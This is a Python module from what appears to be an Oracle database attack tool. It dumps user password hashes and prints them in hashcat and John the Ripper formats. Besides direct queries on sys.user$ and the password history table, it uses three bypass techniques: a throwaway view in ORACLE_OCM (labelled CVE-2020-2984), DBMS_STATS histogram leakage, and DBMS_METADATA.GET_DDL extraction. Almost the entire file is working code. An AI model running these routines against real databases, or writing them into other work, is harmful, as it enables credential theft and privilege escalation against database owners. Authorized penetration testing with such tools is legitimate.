#!/usr/bin/env python3
# -*- coding: utf-8 -*-

from OracleDatabase import OracleDatabase
import logging
from Constants import *
from Info import Info
from Utils import checkOptionsGivenByTheUser, generateRandomString, ErrorSQLRequest
import re

class Passwords (OracleDatabase):
	'''
	Password guesser
	'''
	def __init__(self,args):
		'''
		Constructor
		'''
		logging.debug("Passwords object created")
		OracleDatabase.__init__(self,args)
		self.loadInformationRemoteDatabase()
		self.passwords = []

	def __resetPasswordList__(self):
		'''
		reset self.passwords
		'''
		self.passwords = []
		
	def __getLockedUsernames__(self):
		'''
		Returns a list which contains Oracle usernames (i.e accounts) who are locked
		Return Empty list if an error
		'''
		logging.info("Getting Oracle locked accounts...")
		lockedAccountList = []
		req =  "SELECT username, account_status FROM dba_users WHERE account_status != 'OPEN'"
		results = self.__execQuery__(query=req, ld=['username', 'account_status'])
		if isinstance(results,Exception):
			logging.info("Impossible to get locked Oracle accounts: {0}. Continue with empty list of account locked".format(results))
			return []
		else:
			logging.info("List of Oracle accounts locked gotten: {0}".format(results))
			for anAccount in results: lockedAccountList.append(anAccount['username'])
			return lockedAccountList

	def __tryToGetHashedPasswords__(self, blacklistOfUsernames=[]):
		'''
		Try to get hashed password
		If username is in the blacklist (blacklistOfUsernames), the account is not returned in results
		In Oracle 11g-12c+: select name, password, spare4 from sys.user$
		In Oracle 9-10: SELECT username, password FROM DBA_USERS;
		Notice: Some DBA users as SYSTEM are not able to access to sys.user$ table on 12c and +.
		'''
		currentUsername = ""
		isVersionHigh11 = False
		self.__resetPasswordList__()
		if self.isDBVersionHigherThan11():
			logging.debug("Oracle Database >= 11g, use sys.user$ table for getting passwords")
			req = "SELECT name, password, spare4 FROM sys.user$"
			results = self.__execQuery__(query=req,ld=['name', 'password','spare4'])
			isVersionHigh11 = True
		else :
			logging.debug("Oracle Database < 11g, use DBA_USERS table for getting passwords")
			req =  "SELECT username, password FROM DBA_USERS"
			results = self.__execQuery__(query=req,ld=['username', 'password'])
			isVersionHigh11 = False
		if isinstance(results,Exception):
			logging.info("Impossible to get hashed passwords: {0}".format(results))
			return results
		else :
			logging.info("Get hashed passwords")
			for anAccount in results:
				if isVersionHigh11 == True: currentUsername = anAccount['name']
				else: currentUsername = anAccount['username']
				if currentUsername in blacklistOfUsernames:
					logging.debug("The account {0} will be not in hashed password list because this account is locked".format(currentUsername))
				else :
					self.passwords.append(anAccount)
		return True

	def __tryToGetHashedPasswordsfromHistory__(self):
		'''
		Try to get hashed password from select * from sys.user_history$;
		PASSWORD_REUSE_TIME or/and PASSWORD_REUSE_MAX must be used to have passwords in this table
		'''
		self.__resetPasswordList__()
		req = "SELECT user#, password, password_date FROM sys.user_history$"
		results = self.__execQuery__(query=req,ld=['user#', 'password','password_date'])
		if isinstance(results,Exception):
			logging.info("Impossible to get hashed passwords from the sys.user_history$ table: {0}".format(results))
			return results
		else :
			logging.info("Get hashed passwords from the sys.user_history$ table")
			for l in results:
				self.passwords = results
		return True

	def __tryToGetHashedPasswordsWithOracleOCM__(self, blacklistOfUsernames=[]):
		'''
		Try to get hashed password with Oracle_OCM to bypass restrictions (with system account for example) on 12c and +
		Only valid on Oracle Database >= 12c
		If username is in the blacklist (blacklistOfUsernames), the account is not returned in results
		Return an Error object if a problem. Otherwise return True if hashes has been got. Otherwise False
		'''
		currentUsername = ""
		self.__resetPasswordList__()
		if self.isDBVersionHigherThan12():
			logging.info("Trying to get hashes Oracle_OCM view ")
			randomViewName = generateRandomString(length=10)
			REQ_CREATE_VIEW = "CREATE OR REPLACE VIEW oracle_ocm.{0} AS SELECT name, password, spare4 FROM sys.user$".format(randomViewName)
			REQ_DELETE_VIEW = "DROP VIEW oracle_ocm.{0}".format(randomViewName)
			REQ_GET_PWDS    = "SELECT name, password, spare4 FROM oracle_ocm.{0}".format(randomViewName)
			status = self.__execPLSQL__(REQ_CREATE_VIEW)
			if isinstance(status, Exception):
				#Sometimes error " missing keyword", retry in this case
				if "ORA-00905" in str(status):
					status = self.__execPLSQL__(REQ_CREATE_VIEW)
					if isinstance(status, Exception):
						logging.info("Impossible to create the view in oracle_ocm: {0}".format(self.cleanError(status)))
						return status
			results = self.__execQuery__(query=REQ_GET_PWDS,ld=['name', 'password','spare4'])
			status = self.__execPLSQL__(REQ_DELETE_VIEW)
			if isinstance(status, Exception):
				logging.error("Impossible to drop view in oracle_ocm: {0}".format(self.cleanError(status)))
		else:
			logging.warning("Hashes can not be got with Oracle_OCM. This method is only valid when database is 12c or higher")
			return False
		if isinstance(results, Exception):
			logging.info("Impossible to get hashed passwords: {0}".format(results))
			return results
		else:
			logging.info("Get hashed passwords")
			for anAccount in results:
				currentUsername = anAccount['name']
				if currentUsername in blacklistOfUsernames:
					logging.debug( "The account {0} will be not in hashed password list because this account is locked".format(currentUsername))
				else:
					self.passwords.append(anAccount)
		return True

	def getHashedPasswordsWithDBMS_STATS(self):
		'''
		Try to get user, password and spare4 from sys.user$ with DBMS_STAT module.
		Some users are not allowed to access to user$ table directly (e.g. SYSTEM user). With DBMS_STAT module,
		the user can elevate his privileges and he can access to credetnials stored in user$ table.
		Tested on 18c & 19c but should work in older versions (>=11).
		Privilege required: ANALYZE ANY DICTIONARY or OEM_MONITOR role
		See http://www.red-database-security.com/wp/best_of_oracle_security_2020.pdf for details.
		Return 3 lists: a list of usernames, list of passwords, and a list of spare4.
		Return Exception if an error
		'''
		names, passwords, spare4s = [], [], []
		REQ_GATHER_STATS = """
		BEGIN DBMS_STATS.GATHER_TABLE_STATS(
			ownname => 'SYS',
			tabname => 'USER$',
			method_opt => 'FOR COLUMNS NAME size 255, PASSWORD size 255, SPARE4 size 255');
		END;
		"""
		REQ_SELECT_NAME = "SELECT endpoint_actual_value FROM all_tab_histograms WHERE table_name='USER$' and column_name='NAME'"
		REQ_SELECT_PASSWORD = "SELECT endpoint_actual_value FROM all_tab_histograms WHERE table_name='USER$' and column_name='PASSWORD'"
		REQ_SELECT_SPARE4 = "SELECT endpoint_actual_value FROM all_tab_histograms WHERE table_name='USER$' and column_name='SPARE4'"
		REQ_DEL_STATS = """
		BEGIN DBMS_STATS.DELETE_TABLE_STATS(
   			ownname => 'SYS',
   			tabname => 'USER$');
		END;
		"""
		logging.info("Trying to get hashes with DBMS_STAT module...")
		if self.isDBVersionHigherThan11() == True:
			logging.info("Gather table and column statistics")
			status = self.__execPLSQL__(REQ_GATHER_STATS)
			if isinstance(status, Exception):
				logging.info("Impossible to use DBMS_STAT for getting hashes stored in sys.userp$: {0}".format(status))
				return status, None, None
			logging.info("Get name, password and spare4 columns")
			resultsName = self.__execQuery__(query=REQ_SELECT_NAME, ld=['NAME'])
			if isinstance(resultsName, Exception):
				logging.warning("Impossible to get name via DBMS_STAT: {0}".format(resultsName))
			for aR in resultsName:
				names.append(aR['NAME'])
			resultsPassword = self.__execQuery__(query=REQ_SELECT_PASSWORD, ld=['PASSWORD'])
			if isinstance(resultsPassword, Exception):
				logging.warning("Impossible to get password via DBMS_STAT: {0}".format(resultsPassword))
			for aR in resultsPassword:
				passwords.append(aR['PASSWORD'])
			resultsSpare4 = self.__execQuery__(query=REQ_SELECT_SPARE4, ld=['SPARE4'])
			if isinstance(resultsSpare4, Exception):
				logging.warning("Impossible to get spare4 via DBMS_STAT: {0}".format(resultsSpare4))
			for aR in resultsSpare4:
				spare4s.append(aR['SPARE4'])
			logging.info("Delete table-related statistics")
			status = self.__execPLSQL__(REQ_DEL_STATS)
			if isinstance(status, Exception):
				logging.warning("Impossible to delete table-related statistics: {0}".format(status))
			return names, passwords, spare4s
		else:
			logging.info("Get hashes with DBMS_STAT is only valid when Oracle Database >=11g")
			error = ErrorSQLRequest("Get hashes with DBMS_STAT is only valid when Oracle Database >=11g? It is not the case here.")
			return error, None, None

	def getHashedPasswordsWithDbmsMetadata(self):
		'''
		DBMS_METADATA is an Oracle built-in package designed to export database object definitions as DDL SQL.
		The same statements that would recreate the object from scratch. 
		It's used by tools like expdp (Data Pump export) and Oracle SQL Developer.
		When Oracle exports a user, the DDL must be able to recreate that user with the exact same password on another database. 
		To do that, it uses the special IDENTIFIED BY VALUES clause, which takes the raw stored hash directly, bypassing any hashing step/
		So GET_DDL internally reads SYS.USER$ as SYS (the package runs with definer rights, owned by SYS), 
		extracts the stored hash, and embeds it in the DDL output. 
		We receive the hash without ever directly querying SYS.USER$.
		
		This method can be very useful when you are DBA (but not SYSDBA) on Oracle 19 for example, and you can access to sys.user$ direcly, 
		by missing permissions.
		
		Returns (no hash in DDL) for external users (IDENTIFIED EXTERNALLY) and global users (IDENTIFIED GLOBALLY): no local password stored.
		
		DBMS_METADATA.GET_DDL works from Oracle 9i to 23c
		'''
		creds=[]
		logging.info("Trying to get hashes with DBMS_METADATA module...")
		reqGetUsernamesNoLocked =  "SELECT username FROM dba_users WHERE account_status = 'OPEN' ORDER BY username"
		reqGetHash = "SELECT DBMS_METADATA.GET_DDL('USER', '{0}') FROM dual"
		results = self.__execQuery__(query=reqGetUsernamesNoLocked, ld=['username'])
		if isinstance(results,Exception):
			logging.warning("Impossible to get no locked Oracle accounts: {0}. Continue with empty list of account locked".format(results))
			return False
		for aUserDetail in results:
			username = aUserDetail['username']
			results = self.__execQuery__(query=reqGetHash.format(username), ld=['username'])
			if isinstance(results,Exception):
				logging.warning("Impossible to get hash for user {0}: {1}".format(username, results))
			if len(results)>0 and 'username' in results[0]:
				ddl = results[0]['username'].read()
				m = re.search(r"IDENTIFIED BY VALUES '([^']+)'", ddl)
				if m:
					self.passwords.append({'username':username, 'password':m.group(1)})
				else:
					self.passwords.append({'username':username, 'password':"(no hash in DDL)"})
			else:
				logging.warning("Impossible to get hash for user {0}, no result")
		return True
			

	def printPasswords (self):
		'''
		print passwords
		'''	
		for l in self.passwords:
			if len(l)==3 and 'name' in l and 'spare4' in l and 'password' in l:
				if (l['password']!=None or l['spare4']!=None): self.args['print'].printRaw("{0}; {1}; {2}".format(l['name'], l['password'],l['spare4']))
			elif 'username' in l and 'password' in l:
				if l['password']!=None : self.args['print'].printRaw("{0}:{1}".format(l['username'], l['password']))
			elif 'user#' in l and 'password' in l and 'password_date' in l:
				if l['password']!=None : self.args['print'].printRaw("{0}; {1}; {2}".format(l['user#'], l['password'], l['password_date']))
		
	def printPasswordsOclHashcat (self):
		'''
		print 10g Oracle hashed for hashcat
		'''	
		for l in self.passwords:
			if 'name' in l and 'password' in l:
				if l['password']!=None and ' ' not in l['password']: self.args['print'].printRaw("{1}:{0}".format(l['name'], l['password']))
			elif 'username' in l and 'password' in l:
				if l['password']!=None : self.args['print'].printRaw("{1}:{0}".format(l['username'], l['password']))
			elif 'user#' in l and 'password' in l and 'password_date' in l:
				if l['password']!=None : self.args['print'].printRaw("{0}; {1}; {2}".format(l['user#'], l['password'], l['password_date']))

	def printPasswordsJohn (self):
		'''
		print 10g Oracle hashed for john the ripper
		'''	
		for l in self.passwords:
			if 'name' in l and 'password' in l:
				if l['password']!=None and ' ' not in l['password']: self.args['print'].printRaw("{0}:{1}".format(l['name'], l['password']))
			elif 'username' in l and 'password' in l:
				if l['password']!=None : self.args['print'].printRaw("{0}:{1}".format(l['username'], l['password']))
			elif 'user#' in l and 'password' in l and 'password_date' in l:
				if l['password']!=None : self.args['print'].printRaw("{0}; {1}; {2}".format(l['user#'], l['password'], l['password_date']))

	def printHashcatHashesAndHelp(self):
		'''
		'''
		return self._printHashcatHashes(self.passwords)

	def _printHashcatHashes(self, users: list[dict]):
		"""
		Print hashcat-compatible lines for each Oracle verifier type.
		S: (mode 112)    → USERNAME:hash40:salt20      (use hashcat --username)
		T: (mode 12300)  → USERNAME:hash160             (use hashcat --username)
		H: (mode 3100)   → hash16:USERNAME_UPPER        (username is the DES salt, no prefix)
		users: list of {'username': str, 'password': str}
					password format: 'S:hexhex;T:hexhex;H:hexhex' (any combination)
		"""
		s_lines: list[str] = []
		t_lines: list[str] = []
		h_lines: list[str] = []
		for user in users:
			username: str = user["username"]
			password_field: str = user.get("password") or ""
			for verifier in password_field.split(";"):
				verifier = verifier.strip()
				if verifier.startswith("S:"):
					raw = verifier[2:]
					if len(raw) == 60:
						hash_part = raw[:40]
						salt_part = raw[40:]
						s_lines.append(f"{username}:{hash_part}:{salt_part}")
					else:
						s_lines.append(f"# WARN: unexpected S: length ({len(raw)}) for {username}")
				elif verifier.startswith("T:"):
					raw = verifier[2:]
					t_lines.append(f"{username}:{raw}")
				elif verifier.startswith("H:"):
					raw = verifier[2:]
					# H: uses the Oracle username (uppercase) as DES salt — already embedded
					h_lines.append(f"{raw}:{username.upper()}")
		if s_lines:
			self.args['print'].printRaw("# -- Oracle SHA-1 (S:) -- mode 112 -- use: 'hashcat --username -m 112'")
			for line in s_lines:
				self.args['print'].printRaw(line)
			self.args['print'].printRaw()
		if t_lines:
			self.args['print'].printRaw("# -- Oracle PBKDF2-SHA512 (T:) -- mode 12300 -- use: 'hashcat --username -m 12300'")
			for line in t_lines:
				self.args['print'].printRaw(line)
			self.args['print'].printRaw()
		if h_lines:
			self.args['print'].printRaw("# -- Oracle DES (H:) -- mode 3100 -- use: 'hashcat -m 3100'")
			for line in h_lines:
				self.args['print'].printRaw(line)
			self.args['print'].printRaw()

			
	def testAll(self):
		'''
		Test all functions
		'''
		self.args['print'].subtitle("Hashed Oracle passwords ?")
		logging.info("Try to get Oracle hashed passwords")
		status = self.__tryToGetHashedPasswords__()
		if status == True :
			self.args['print'].goodNews("OK")
		else : 
			self.args['print'].badNews("KO")
			self.args['print'].subtitle("Hashed Oracle passwords with a view in ORACLE_OCM?")
			logging.info("Try to get Oracle hashed passwords with an ORACLE_OCM view")
			status = self.__tryToGetHashedPasswordsWithOracleOCM__()
			if status == True:
				self.args['print'].goodNews("OK")
			else:
				self.args['print'].badNews("KO")
			self.args['print'].subtitle("Hashed Oracle passwords with a view in DBMS_STAT?")
			logging.info("Try to get Oracle hashed passwords via DBMS_STAT")
			names, passwords, spare4 = self.getHashedPasswordsWithDBMS_STATS()
			if isinstance(names, Exception):
				self.args['print'].badNews("KO")
			else:
				self.args['print'].goodNews("OK")
		self.args['print'].subtitle("Hashed Oracle passwords from history?")
		logging.info("Try to get Oracle hashed passwords from the history table")
		status = self.__tryToGetHashedPasswordsfromHistory__()
		if status == True :
			self.args['print'].goodNews("OK")
		else : 
			self.args['print'].badNews("KO")
		self.args['print'].subtitle("Hashed Oracle passwords with DBMS_METADATA.GET_DDL ?")
		logging.info("Try to get Oracle hashed passwords with DBMS_METADATA.GET_DDL")
		status = self.getHashedPasswordsWithDbmsMetadata()
		if status == True :
			self.args['print'].goodNews("OK")
		else : 
			self.args['print'].badNews("KO")

def runPasswordsModule(args):
	'''
	Run the Passwords module
	'''
	status = True
	if checkOptionsGivenByTheUser(args,["test-module","get-passwords","get-passwords-ocm","get-passwords-from-history", "get-passwords-not-locked","get-passwords-ocm-not-locked","get-passwords-dbms-stats", "get-passwords-ddl"]) == False : return EXIT_MISS_ARGUMENT
	passwords = Passwords(args)
	status = passwords.connection(stopIfError=True)
	if ('info' in args)==False:
		info = Info(args)
		info.loadInformationRemoteDatabase()
		args['info'] = info
	if args['test-module'] == True :
		args['print'].title("Test if hashed passwords can be got")
		status = passwords.testAll()
	if args['get-passwords'] == True :
		args['print'].title("Try to get Oracle hashed passwords")
		status = passwords.__tryToGetHashedPasswords__()
		if status == True :
			args['print'].goodNews("Here are Oracle hashed passwords (some accounts can be locked):")
			passwords.printPasswords()
			args['print'].goodNews("Here are 10g Oracle hashed passwords for oclHashcat (some accounts can be locked):")
			passwords.printPasswordsOclHashcat()
			args['print'].goodNews("Here are 10g Oracle hashed passwords for John the Ripper (some accounts can be locked):")
			passwords.printPasswordsJohn()
		else : 
			args['print'].badNews("Impossible to get hashed passwords: {0}".format(status))
	if args['get-passwords-ocm'] == True :
		args['print'].title("Try to get Oracle hashed passwords with an ORACLE_OCM view (CVE-2020-2984)")
		status = passwords.__tryToGetHashedPasswordsWithOracleOCM__()
		if status == True :
			args['print'].goodNews("Here are Oracle hashed passwords (some accounts can be locked):")
			passwords.printPasswords()
			args['print'].goodNews("Here are 10g Oracle hashed passwords for oclHashcat (some accounts can be locked):")
			passwords.printPasswordsOclHashcat()
			args['print'].goodNews("Here are 10g Oracle hashed passwords for John the Ripper (some accounts can be locked):")
			passwords.printPasswordsJohn()
		else :
			args['print'].badNews("Impossible to get hashed passwords with an ORACLE_OCM view: {0}".format(status))
	if args['get-passwords-not-locked'] == True :
		args['print'].title("Try to get Oracle hashed passwords when the account is not locked")
		blacklistOfUsernames = passwords.__getLockedUsernames__()
		status = passwords.__tryToGetHashedPasswords__(blacklistOfUsernames)
		if status == True :
			args['print'].goodNews("Here are Oracle hashed passwords (all accounts are opened, not locked):")
			passwords.printPasswords()
			args['print'].goodNews("Here are 10g Oracle hashed passwords for oclHashcat (all accounts are opened, not locked):")
			passwords.printPasswordsOclHashcat()
			args['print'].goodNews("Here are 10g Oracle hashed passwords for John the Ripper (all accounts are opened, not locked):")
			passwords.printPasswordsJohn()
		else : 
			args['print'].badNews("Impossible to get hashed passwords: {0}".format(status))
	if args['get-passwords-ocm-not-locked'] == True :
		args['print'].title("Try to get Oracle hashed passwords with an ORACLE_OCM view (CVE-2020-2984) when the account is not locked")
		blacklistOfUsernames = passwords.__getLockedUsernames__()
		status = passwords.__tryToGetHashedPasswordsWithOracleOCM__(blacklistOfUsernames)
		if status == True :
			args['print'].goodNews("Here are Oracle hashed passwords (all accounts are opened, not locked):")
			passwords.printPasswords()
			args['print'].goodNews("Here are 10g Oracle hashed passwords for oclHashcat (some accounts can be locked):")
			passwords.printPasswordsOclHashcat()
			args['print'].goodNews("Here are 10g Oracle hashed passwords for John the Ripper (some accounts can be locked):")
			passwords.printPasswordsJohn()
		else :
			args['print'].badNews("Impossible to get hashed passwords with an ORACLE_OCM view: {0}".format(status))
	if args['get-passwords-from-history'] == True :
		args['print'].title("Try to get Oracle hashed passwords from history")
		status = passwords.__tryToGetHashedPasswordsfromHistory__()
		if status == True :
			args['print'].goodNews("Here are Oracle hashed passwords:")
			passwords.printPasswords()
		else : 
			args['print'].badNews("Impossible to get hashed passwords from history: {0}".format(status))
	if args['get-passwords-dbms-stats'] == True:
		names, passwords, spare4 = passwords.getHashedPasswordsWithDBMS_STATS()
		if isinstance(names, Exception):
			args['print'].badNews("Impossible to get hashed passwords with DBMS_STAT: {0}".format(names))
		else:
			args['print'].goodNews("Here are Oracle hashed passwords got with DBMS_STAT")
			logging.warning("Notice: With this method, impossible to have a link between passwords ('password' & 'spare4' culumns) and usernames ('name' column)")
			args['print'].goodNews("'name' column of sys.user$:")
			for aR in names:
				args['print'].printRaw(aR)
			args['print'].goodNews("'password' column of sys.user$:")
			for aR in passwords:
				args['print'].printRaw(aR)
			args['print'].goodNews("'spare4' column of sys.user$:")
			for aR in spare4:
				args['print'].printRaw(aR)
	if args['get-passwords-ddl'] == True:
		status = passwords.getHashedPasswordsWithDbmsMetadata()
		if status == True :
			args['print'].goodNews("Here are Oracle hashed passwords extracted with DBMS_METADATA.GET_DDL method")
			passwords.printHashcatHashesAndHelp()
		else : 
			args['print'].badNews("Impossible to get hashed passwords with DBMS_METADATA.GET_DDL method: {0}".format(status))

